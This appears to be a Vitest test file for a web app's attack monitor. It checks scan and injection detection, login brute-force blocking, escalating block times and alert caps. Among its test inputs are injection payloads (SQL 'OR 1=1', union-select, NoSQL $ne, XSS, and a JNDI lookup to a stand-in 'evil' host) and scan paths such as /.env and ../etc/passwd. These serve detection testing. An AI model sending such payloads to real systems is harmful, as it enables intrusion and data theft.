import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";

// Attack monitor (lib/securityMonitor.ts) — detection, thresholds, the
// "never auto-block real users' networks" rule, block escalation, caps.

vi.hoisted(() => {
  process.env.JWT_ACCESS_SECRET = process.env.JWT_ACCESS_SECRET || "test-access-secret";
  process.env.JWT_REFRESH_SECRET = process.env.JWT_REFRESH_SECRET || "test-refresh-secret";
});

// ── In-memory stand-ins for the three tables ───────────────────
const db = vi.hoisted(() => ({
  incidents: [] as any[],
  blocked: new Map<string, any>(),
  trusted: [] as any[],
  users: [] as any[],
  seq: 0,
}));
vi.mock("../src/lib/prisma", () => ({
  prisma: {
    securityIncident: {
      create: async ({ data }: any) => { const row = { id: `inc${++db.seq}`, ...data }; db.incidents.push(row); return row; },
      update: async ({ where, data }: any) => {
        const row = db.incidents.find((r) => r.id === where.id);
        for (const [k, v] of Object.entries(data)) row[k] = (v as any)?.increment !== undefined ? row[k] + (v as any).increment : v;
        return row;
      },
    },
    blockedIp: {
      findUnique: async ({ where }: any) => db.blocked.get(where.ip) ?? null,
      upsert: async ({ where, create, update }: any) => {
        const prev = db.blocked.get(where.ip);
        const row = prev ? { ...prev, ...update, updatedAt: new Date() } : { ...create, blockedHits: 0, updatedAt: new Date() };
        db.blocked.set(where.ip, row); return row;
      },
      updateMany: async ({ where, data }: any) => {
        const row = db.blocked.get(where.ip);
        if (!row || (where.unblockedAt === null && row.unblockedAt)) return { count: 0 };
        for (const [k, v] of Object.entries(data)) row[k] = (v as any)?.increment !== undefined ? (row[k] ?? 0) + (v as any).increment : v;
        return { count: 1 };
      },
      findMany: async () => [...db.blocked.values()].filter((r) => !r.unblockedAt),
    },
    trustedIp: { findMany: async () => db.trusted },
    user: {
      findMany: async () => db.users,
      findUnique: async ({ where }: any) => db.users.find((u) => u.id === where.id) ?? null,
    },
    $queryRaw: async () => [],
  },
  withRetry: (f: any) => f(),
}));
const sendEmail = vi.hoisted(() => vi.fn(async () => {}));
vi.mock("../src/utils/email", () => ({ sendEmail, esc: (v: unknown) => String(v) }));
vi.mock("../src/lib/webPush", () => ({ sendPushToUserAnyOrg: vi.fn(async () => {}) }));
vi.mock("../src/lib/geoip", async (orig) => ({ ...(await orig<any>()), lookupIp: vi.fn(async () => null) }));

import {
  ipKey, isPrivateKey, scanSignature, injectionSignature, noteSignal, isKeyBlocked, blockedKeyOf,
  unblockIp, setTrusted, securityStateSnapshot, flushNow, BLOCK_STEPS_MS, securityMonitorForTest as T,
} from "../src/lib/securityMonitor";
import { blockedIpGuard, attackSignals } from "../src/middleware/securityGuard";
import { signAccessToken } from "../src/lib/jwt";

const fakeReq = (ip: string, extra: Partial<any> = {}) => ({
  headers: { "x-forwarded-for": ip, "user-agent": "curl/8", ...(extra.headers ?? {}) },
  method: extra.method ?? "POST", originalUrl: extra.originalUrl ?? "/api/auth/login", url: extra.originalUrl ?? "/api/auth/login",
  path: extra.path ?? (extra.originalUrl ?? "/api/auth/login").split("?")[0],
  socket: { remoteAddress: "10.0.0.1" }, body: extra.body,
}) as any;
const fakeRes = () => {
  const r: any = { statusCode: 200, body: undefined };
  r.status = (c: number) => { r.statusCode = c; return r; };
  r.json = (b: unknown) => { r.body = b; return r; };
  r.send = (b: unknown) => { r.body = b; return r; };
  return r;
};
const settle = async () => { for (let i = 0; i < 10; i++) await new Promise((r) => setImmediate(r)); };
const fail = (ip: string, email = "victim@example.com") => noteSignal(fakeReq(ip), "LOGIN_ATTACK", { email, detail: "Wrong password" });

let now = Date.parse("2026-12-26T10:00:00Z");
beforeEach(() => {
  T.reset();
  now = Date.parse("2026-12-26T10:00:00Z");
  T.setClock(() => now);
  db.incidents = []; db.blocked.clear(); db.trusted = []; db.users = [{ id: "sa1", email: "owner@platform.test", name: "Owner", isSuperAdmin: true, isActive: true }];
  sendEmail.mockClear();
  delete process.env.SECURITY_ALERTS;
});
afterEach(() => T.reset());

describe("addresses", () => {
  it("keys IPv4 as-is, IPv6 by its /64, ignores junk", () => {
    expect(ipKey("203.0.113.9")).toBe("203.0.113.9");
    expect(ipKey("::ffff:203.0.113.9")).toBe("203.0.113.9");
    expect(ipKey("2401:4900:1c2a:3b4c:a1:b2:c3:d4")).toBe("2401:4900:1c2a:3b4c::/64");
    expect(ipKey("2401:4900:1c2a:3b4c::1")).toBe("2401:4900:1c2a:3b4c::/64");
    expect(ipKey("not-an-ip")).toBe("");
    expect(ipKey("")).toBe("");
  });
  it("treats internal networks as private (never blocked)", () => {
    for (const ip of ["10.1.2.3", "172.20.0.1", "192.168.1.5", "127.0.0.1", "100.64.3.4"]) expect(isPrivateKey(ipKey(ip))).toBe(true);
    expect(isPrivateKey(ipKey("::1"))).toBe(true);
    expect(isPrivateKey(ipKey("fd12:3456:789a:1::1"))).toBe(true);
    expect(isPrivateKey(ipKey("8.8.8.8"))).toBe(false);
    expect(isPrivateKey(ipKey("2401:4900::1"))).toBe(false);
  });
});

describe("detectors", () => {
  it("spots vulnerability scans but not real app URLs", () => {
    for (const u of ["/.env", "/api/.git/config", "/wp-login.php", "/phpmyadmin/index.php", "/api/../../etc/passwd", "/backup.sql", "/cgi-bin/luci", "/vendor/phpunit/x", "/%2e%2e/%2e%2e/etc"]) {
      expect(scanSignature(u), u).not.toBeNull();
    }
    for (const u of ["/api/cars/leads?search=env&page=1", "/api/super-admin/users", "/api/health", "/api/documents/123/download", "/api/auth/login", "/api/inventory?q=php%20book"]) {
      expect(scanSignature(u), u).toBeNull();
    }
  });
  it("spots injection but not ordinary text", () => {
    expect(injectionSignature("/api/leads", { notes: "onboarding = done, on hold = no" })).toBeNull();
    expect(injectionSignature("/api/leads", { message: "Hi {{name}}, your car is ready" })).toBeNull();
    expect(injectionSignature("/api/leads", { notes: "Ram's and Shyam's car, price = 5 lakh; client said ' or 1=1" })).toBeNull();
    expect(injectionSignature("/api/auth/login", { email: "a@b.com", password: "<script>x</script>" })).toBeNull();
    expect(injectionSignature("/api/leads", { notes: "<script>alert(1)</script>" })).toMatch(/script/);
    expect(injectionSignature("/api/leads", { name: '<img src=x onerror="alert(1)">' })).toMatch(/script/);
    expect(injectionSignature("/api/auth/login", { email: { $ne: null }, password: "x" })).toMatch(/operator/);
    expect(injectionSignature("/api/auth/login", { email: "admin@x.com' OR 1=1 --", password: "x" })).toMatch(/SQL/);
    expect(injectionSignature("/api/parties?search=1%27%20union%20select%20password%20from%20users", undefined)).toMatch(/SQL/);
    expect(injectionSignature("/api/x", { a: "${jndi:ldap://evil/x}" })).toMatch(/template/);
  });
});

describe("forced logins", () => {
  it("records at 5 failures and blocks at 10 (1 hour)", async () => {
    for (let i = 0; i < 4; i++) fail("203.0.113.10");
    await settle();
    expect(db.incidents).toHaveLength(0);
    fail("203.0.113.10");
    await settle();
    expect(db.incidents).toHaveLength(1);
    expect(db.incidents[0]).toMatchObject({ ip: "203.0.113.10", kind: "LOGIN_ATTACK", count: 5 });
    for (let i = 0; i < 5; i++) fail("203.0.113.10");
    await settle();
    expect(isKeyBlocked("203.0.113.10")).toBe(true);
    expect(db.blocked.get("203.0.113.10").blockedUntil.getTime() - now).toBe(BLOCK_STEPS_MS[0]);
    await flushNow();
    expect(db.incidents[0].count).toBe(10);
    expect(db.incidents[0].autoBlocked).toBe(true);
    expect(db.incidents[0].emails).toEqual(["victim@example.com"]);
    expect(isKeyBlocked("203.0.113.11")).toBe(false);
  });

  it("blocks one address trying 5 different accounts", async () => {
    for (let i = 0; i < 5; i++) fail("203.0.113.20", `user${i}@example.com`);
    await settle();
    expect(isKeyBlocked("203.0.113.20")).toBe(true);
    expect(db.blocked.get("203.0.113.20").reason).toMatch(/5 different accounts/);
  });

  it("forgets failures outside the 15-minute window", async () => {
    for (let i = 0; i < 9; i++) fail("203.0.113.30");
    now += 16 * 60_000;
    fail("203.0.113.30"); fail("203.0.113.30");
    await settle();
    expect(isKeyBlocked("203.0.113.30")).toBe(false);
  });

  it("never auto-blocks a network real users signed in from — alerts instead", async () => {
    T.markKnownGood("203.0.113.40");
    for (let i = 0; i < 15; i++) fail("203.0.113.40");
    await settle(); await flushNow();
    expect(isKeyBlocked("203.0.113.40")).toBe(false);
    expect(db.incidents[0].note).toMatch(/Real users have signed in/);
  });

  it("never auto-blocks trusted or private addresses, or when it can't check", async () => {
    await setTrusted("203.0.113.50", true);
    for (let i = 0; i < 12; i++) fail("203.0.113.50");
    for (let i = 0; i < 12; i++) fail("192.168.1.20");
    await settle();
    expect(isKeyBlocked("203.0.113.50")).toBe(false);
    expect(isKeyBlocked("192.168.1.20")).toBe(false);
    T.setKnownGoodReady(false);
    for (let i = 0; i < 12; i++) fail("203.0.113.51");
    await settle();
    expect(isKeyBlocked("203.0.113.51")).toBe(false);
  });

  it("blocks repeat offenders longer: 1h → 24h → 7 days", async () => {
    for (const step of BLOCK_STEPS_MS) {
      for (let i = 0; i < 10; i++) fail("203.0.113.60");
      await settle();
      expect(db.blocked.get("203.0.113.60").blockedUntil.getTime() - now).toBe(step);
      now += step + 60_000; // block runs out
      expect(isKeyBlocked("203.0.113.60")).toBe(false);
      now += 31 * 60_000;   // and the incident goes quiet
    }
  });

  it("unblocking starts the address from a clean slate", async () => {
    for (let i = 0; i < 10; i++) fail("203.0.113.70");
    await settle();
    expect(isKeyBlocked("203.0.113.70")).toBe(true);
    await unblockIp("203.0.113.70");
    expect(isKeyBlocked("203.0.113.70")).toBe(false);
    fail("203.0.113.70");
    await settle();
    expect(isKeyBlocked("203.0.113.70")).toBe(false);
  });
});

describe("other attacks", () => {
  it("blocks a scanner after 3 probes", async () => {
    for (const p of ["/.env", "/wp-login.php", "/.git/config"]) {
      const res = fakeRes(); const next = vi.fn();
      attackSignals(fakeReq("198.51.100.5", { method: "GET", originalUrl: p }), res, next);
      expect(res.statusCode).toBe(404); expect(next).not.toHaveBeenCalled();
    }
    await settle();
    expect(isKeyBlocked("198.51.100.5")).toBe(true);
  });

  it("lets normal requests through untouched", () => {
    const res = fakeRes(); const next = vi.fn();
    attackSignals(fakeReq("198.51.100.6", { method: "POST", originalUrl: "/api/cars/leads", body: { notes: "onboarding = done" } }), res, next);
    expect(next).toHaveBeenCalled(); expect(res.statusCode).toBe(200);
    expect(securityStateSnapshot().trackedAddresses).toBe(0);
  });

  it("signed-in users collecting 403s are reported, never auto-blocked", async () => {
    for (let i = 0; i < 130; i++) noteSignal(fakeReq("198.51.100.7"), "ACCESS_PROBING", { userId: "u1", email: "staff@org.test" });
    await settle();
    expect(isKeyBlocked("198.51.100.7")).toBe(false);
    expect(db.incidents).toHaveLength(1);
  });
});

describe("guard", () => {
  it("refuses blocked addresses with a clear message, except health checks and super admins", async () => {
    for (let i = 0; i < 10; i++) fail("203.0.113.80");
    await settle();
    const res = fakeRes(); const next = vi.fn();
    await blockedIpGuard(fakeReq("203.0.113.80", { method: "GET", originalUrl: "/api/cars/leads" }), res, next);
    expect(res.statusCode).toBe(403);
    expect(res.body).toMatchObject({ code: "IP_BLOCKED" });
    expect(next).not.toHaveBeenCalled();

    const ok1 = vi.fn();
    await blockedIpGuard(fakeReq("203.0.113.80", { method: "GET", originalUrl: "/api/health" }), fakeRes(), ok1);
    expect(ok1).toHaveBeenCalled();

    const token = signAccessToken({ userId: "sa1", email: "owner@platform.test", isSuperAdmin: true });
    const ok2 = vi.fn();
    await blockedIpGuard(fakeReq("203.0.113.80", { method: "GET", originalUrl: "/api/super-admin/security/overview", headers: { authorization: `Bearer ${token}` } }), fakeRes(), ok2);
    expect(ok2).toHaveBeenCalled();

    const ok3 = vi.fn();
    await blockedIpGuard(fakeReq("203.0.113.81", { method: "GET", originalUrl: "/api/cars/leads" }), fakeRes(), ok3);
    expect(ok3).toHaveBeenCalled();
    expect(blockedKeyOf(fakeReq("203.0.113.81"))).toBeNull();
  });
});

describe("limits", () => {
  it("emails super admins in production mode, at most 30 alerts an hour", async () => {
    process.env.SECURITY_ALERTS = "on";
    for (let a = 0; a < 35; a++) for (let i = 0; i < 10; i++) fail(`203.0.114.${a}`);
    await settle();
    expect(sendEmail).toHaveBeenCalledTimes(30);
    expect(sendEmail.mock.calls[0][0]).toMatchObject({ to: "owner@platform.test" });
  });

  it("doesn't email from local development", async () => {
    for (let i = 0; i < 10; i++) fail("203.0.113.90");
    await settle();
    expect(isKeyBlocked("203.0.113.90")).toBe(true);
    expect(sendEmail).not.toHaveBeenCalled();
  });

  it("keeps memory bounded under a flood of forged addresses", () => {
    for (let i = 0; i < 25_000; i++) noteSignal(fakeReq(`11.${(i >> 16) & 255}.${(i >> 8) & 255}.${i & 255}`), "FLOOD");
    expect(securityStateSnapshot().trackedAddresses).toBeLessThanOrEqual(20_000);
  });

  it("caps how many incidents are saved when thousands of addresses attack at once", async () => {
    for (let i = 0; i < 300; i++) noteSignal(fakeReq(`12.0.${i >> 8}.${i & 255}`, { originalUrl: "/.env" }), "SCAN");
    await settle();
    expect(db.incidents.length).toBe(120);
  });
});
